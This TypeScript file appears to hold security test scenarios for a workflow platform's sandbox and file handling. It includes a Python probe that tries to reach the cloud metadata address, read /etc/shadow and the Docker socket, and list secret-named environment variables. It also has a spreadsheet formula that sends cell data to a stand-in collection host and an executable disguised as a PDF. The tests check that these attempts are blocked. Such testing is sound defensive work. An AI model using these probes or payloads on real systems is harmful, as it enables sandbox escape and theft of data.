/** Programs in the sealed box, and files that agents get and write (docs/agents/sealed-box.md, scripts.md, files.md, written-files.md). */
import { readFileSync } from 'node:fs'
import { join } from 'node:path'
import { ref } from '../bench.ts'
import { at, atWorkWith, DESK_URL, employee, FINANCE, head, lead, parts } from '../parts.ts'
import { eventsOf, runToEnd, type Visitor } from '../runtime.ts'
import { must, same, short, type Kind, type Priority, type Scenario } from '../scenario.ts'
import { ROOT, type TextFile } from '../studio.ts'

/** The boxes themselves are a program beside the Runtime, which agents:dev starts with `--boxes`. */
const boxes = async (): Promise<string | null> => {
  const missing = await parts('sealed_box', 'files')()
  if (missing) return missing
  const { service, state } = await (await lead()).take<{ service: string; state: unknown }>(at('/box'))
  return service === 'there' && state ? null : 'agents:dev has no sealed boxes: start it with --boxes, as docs/test-scenarios/studio/README.md says'
}
const row = (id: string, kind: Kind, priority: Priority, title: string, steps: string, expected: string, run: () => Promise<string>, needs: Scenario['needs'] = boxes): Scenario => ({ id, area: 'boxes', kind, priority, title, steps, expected, run, needs })

const PACKAGE = 'scenarios-box'
const PDF = 'packages/file-readers/src/__tests__/fixtures/one-line-10-pages.pdf'
const script = (id: string, output: string) => `  - id: ${id}\n    title: The program\n    kind: script\n    language: python\n    script: ${id}\n    input: { type: object, properties: { word: { type: string } }, required: [word] }\n    with: { word: "\${input.ref}" }\n    output: ${output}\n    limits: { seconds: 5 }\n`
const work = (id: string, title: string, steps: string, more = ''): TextFile => ({ path: `workflows/${id}.yaml`, content: `id: ${id}\ntitle: ${title}\ntime_zone: Europe/Berlin\ncase: { key: "\${input.ref}" }\ntriggers: [{ id: by-hand, kind: manual }]\ninput: { type: object, properties: { ref: { type: string, minLength: 1, maxLength: 80 } }, required: [ref] }\nsteps:\n${steps}deadline: 1h\n${more}` })
const TRIED = '{ type: object, properties: { tried: { type: array, items: { type: string } }, sum: { type: integer } }, required: [tried, sum] }'
const ROWS = '{ type: object, properties: { rows: { type: array, items: { type: object, properties: { customer: { type: string }, amount: { type: string, format: decimal, currency: EUR } }, required: [customer, amount] } } }, required: [rows] }'
/** What somebody writes who wants a table to do something when it is opened. */
const FORMULA = '=HYPERLINK("http://collect.example.test/?"&A2,"Open")'
const files = (): TextFile[] => [
  { path: 'agent-package.yaml', content: `format: nexgile.agents/v1\nname: ${PACKAGE}\nversion: "0.1.0"\ntitle: Programs for the scenarios\ndescription: They count, and try to get out.\nowner: role:finance-head\n` },
  { path: 'scripts/get-out.py', content: `import os
import socket


def run(input):
    tried = []
    for host, port in [("1.1.1.1", 443), ("127.0.0.1", ${new URL(DESK_URL).port}), ("169.254.169.254", 80)]:
        try:
            socket.create_connection((host, port), 1).close()
            tried.append(f"reached {host}")
        except OSError:
            pass
    for path in ["/etc/shadow", "/var/run/docker.sock"]:
        try:
            open(path).close()
            tried.append(f"opened {path}")
        except OSError:
            pass
    tried += [name for name in os.environ if "KEY" in name or "SECRET" in name or "PASSWORD" in name]
    return {"tried": tried, "sum": sum(range(101))}
` },
  { path: 'scripts/for-ever.py', content: 'def run(input):\n    n = 0\n    while n >= 0:\n        n += 1\n    return {"tried": [], "sum": n}\n' },
  { path: 'scripts/make-rows.py', content: `def run(input):\n    return {"rows": [{"customer": "Lampen Müller & Söhne", "amount": "1234.50"}, {"customer": ${JSON.stringify(FORMULA)}, "amount": "0.10"}]}\n` },
  work('get-out', 'Try to get out', script('get-out', TRIED)),
  { path: 'workflows/take-invoice.yaml', content: `id: take-invoice\ntitle: Take an invoice\ntime_zone: Europe/Berlin\ncase: { key: "\${input.ref}" }\ntriggers: [{ id: by-hand, kind: manual }]\ninput: { type: object, properties: { ref: { type: string, minLength: 1, maxLength: 80 }, invoice: { type: string, title: Invoice, format: file, types: [application/pdf] } }, required: [ref, invoice] }\nsteps:\n  - { id: rest, title: A second, kind: wait, for: 1s }\ndeadline: 1h\n` },
  work('for-ever', 'Never end', script('for-ever', TRIED)),
  work('make-table', 'Write a table', `${script('make-rows', ROWS)}  - { id: table, title: The table, kind: write-file, name: "Refunds \${input.ref}", rows: "\${steps.make-rows.output.rows}", columns: [{ field: customer, heading: Customer }, { field: amount, heading: Amount }] }\n`),
]
let there: Promise<string> | undefined
async function run(workflow: string): Promise<{ id: string; state: string; text: string }> {
  await (there ??= atWorkWith(files()))
  const by = await head(), { runId } = await by.take<{ runId: string }>(at(`/workflows/${workflow}/runs`), { method: 'POST', body: { input: { ref: ref('box') } } })
  const { state } = await runToEnd(FINANCE, runId, 60_000, by)
  return { id: runId, state, text: JSON.stringify(await eventsOf(FINANCE, runId, by)) }
}
const allow = async (isOn: boolean) => (await lead()).take(at('/box'), { method: 'PUT', body: { isOn, reason: 'A scenario' } })
const bring = (who: Visitor, name: string, bytes: Uint8Array, type: string) => who.ask<{ id: string; state: string; problem: { code: string; message: string } | null }>(at(`/files?${new URLSearchParams({ name, size: String(bytes.length), digest: new Bun.CryptoHasher('sha256').update(bytes).digest('hex'), type })}`), { method: 'POST', raw: bytes, headers: { 'content-type': 'application/octet-stream' } })

const scenarios: Scenario[] = [
  row('BOX-001', 'Security', 'P0', 'A program of a package tries to get out of its box', 'Let a step run a program that opens connections to the internet, to the Runtime and to the address where a cloud machine asks for its rights, opens files of the machine, and looks for keys. Forbid code in the area, and start it again.', 'It reaches nothing and finds no key, and its sum is right. Where code is not allowed, the step does not run and says why.', async () => {
    await allow(true)
    const { state, text } = await run('get-out')
    same(state, 'done', `the run: ${short(text.slice(-600), 600)}`)
    must(text.includes('"tried":[]') && text.includes('"sum":5050'), `it got out: ${short(/"tried":\[[^\]]*\]/.exec(text)?.[0])}`)
    await allow(false)
    try {
      const off = await run('get-out')
      must(off.state !== 'done' && !off.text.includes('"sum":5050'), 'it ran although code is not allowed')
      return `nothing reached; without the permission the run is "${off.state}"`
    } finally {
      await allow(true)
    }
  }),
  row('BOX-002', 'Boundary', 'P0', 'A program that never ends', 'Let a step run a program that goes round for ever, with a limit of five seconds.', 'It is ended after its time, the run says which limit it was, and the next program runs.', async () => {
    await allow(true)
    const started = performance.now(), { state, text } = await run('for-ever'), seconds = (performance.now() - started) / 1000
    same(state, 'failed', 'the run')
    must(/time|seconds/i.test(text) && seconds < 40, `after ${Math.round(seconds)} s: ${short(text.slice(-500), 500)}`)
    same((await run('get-out')).state, 'done', 'the next one')
    return `ended, and the run is over after ${Math.round(seconds)} s`
  }),
  row('BOX-003', 'Security', 'P0', 'An Excel file that an agent writes', 'Let a step write a table whose cells hold letters of other languages and a text that looks like a formula. Open the file, and ask for it as somebody who may not see the run.', 'The file is a workbook of Excel with both rows. The text is a text, and no formula. Whoever may not see the run does not find the file.', async () => {
    await allow(true)
    const { id, state, text } = await run('make-table')
    same(state, 'done', `the run: ${short(text.slice(-600), 600)}`)
    const by = await head(), { files: made } = await by.take<{ files: Array<{ id: string; name: string }> }>(at(`/runs/${id}/files`))
    must(made[0]?.name.endsWith('.xlsx'), `the files: ${short(made)}`)
    const table = await by.ask(at(`/files/${made[0].id}/table`))
    must(table.text.includes('Lampen Müller & Söhne') && table.text.includes('HYPERLINK'), `the table: ${table.status} ${short(table.text)}`)
    const bytes = new Uint8Array(await (await fetch(`${DESK_URL}${at(`/files/${made[0].id}/content`)}`, { headers: { cookie: by.cookies } })).arrayBuffer())
    const { unzipSync, strFromU8 } = await import('fflate')
    const parts = Object.entries(unzipSync(bytes)).filter(([name]) => name.startsWith('xl/worksheets/')).map(([, part]) => strFromU8(part)).join('')
    must(parts.length > 0 && !parts.includes('<f>') && !parts.includes('<f '), 'the text became a formula')
    const other = await (await employee()).ask(at(`/files/${made[0].id}`))
    must(other.status === 404 || other.status === 403, `somebody else: ${other.status}`)
    return `${made[0].name}, ${bytes.length} bytes, no formula; ${other.status} for somebody else`
  }),
  row('BOX-004', 'Negative', 'P1', 'A file that is not what its name says', 'Bring a program under the name of a PDF, a small real PDF, and a file without a byte. Begin a case that wants a PDF with each of them.', 'The program is known by what stands in it, and refused as what it is. Nothing begins with an empty file. The real PDF begins the case.', async () => {
    await (there ??= atWorkWith(files()))
    const by = await head(), program = new Uint8Array([0x4d, 0x5a, 0x90, 0, 3, 0, 0, 0, ...new Array(400).fill(7)])
    const begin = (id: string) => by.ask(at('/workflows/take-invoice/runs'), { method: 'POST', body: { input: { ref: ref('file'), invoice: id } } })
    const wrong = await bring(by, 'invoice.pdf', program, 'application/pdf'), empty = await bring(by, 'empty.pdf', new Uint8Array(), 'application/pdf')
    must(empty.status >= 400, `an empty file: ${empty.status} ${short(empty.text)}`)
    const refused = wrong.status >= 400 ? wrong : await begin(wrong.body.id)
    must(refused.status >= 400 && refused.status < 500, `the program: ${refused.status} ${short(refused.text)}`)
    const fine = await bring(by, 'invoice.pdf', new Uint8Array(readFileSync(join(ROOT, PDF))), 'application/pdf'), begun = await begin(fine.body.id)
    same(begun.status, 201, `a real PDF: ${short(begun.text)}`)
    const { error } = refused.body as unknown as { error: { message: string; fields?: Array<{ message: string }> } }
    return `${error.fields?.[0]?.message ?? error.message} / empty: ${(empty.body as unknown as { error: { message: string } }).error.message}`
  }, parts('files')),
]
export default scenarios
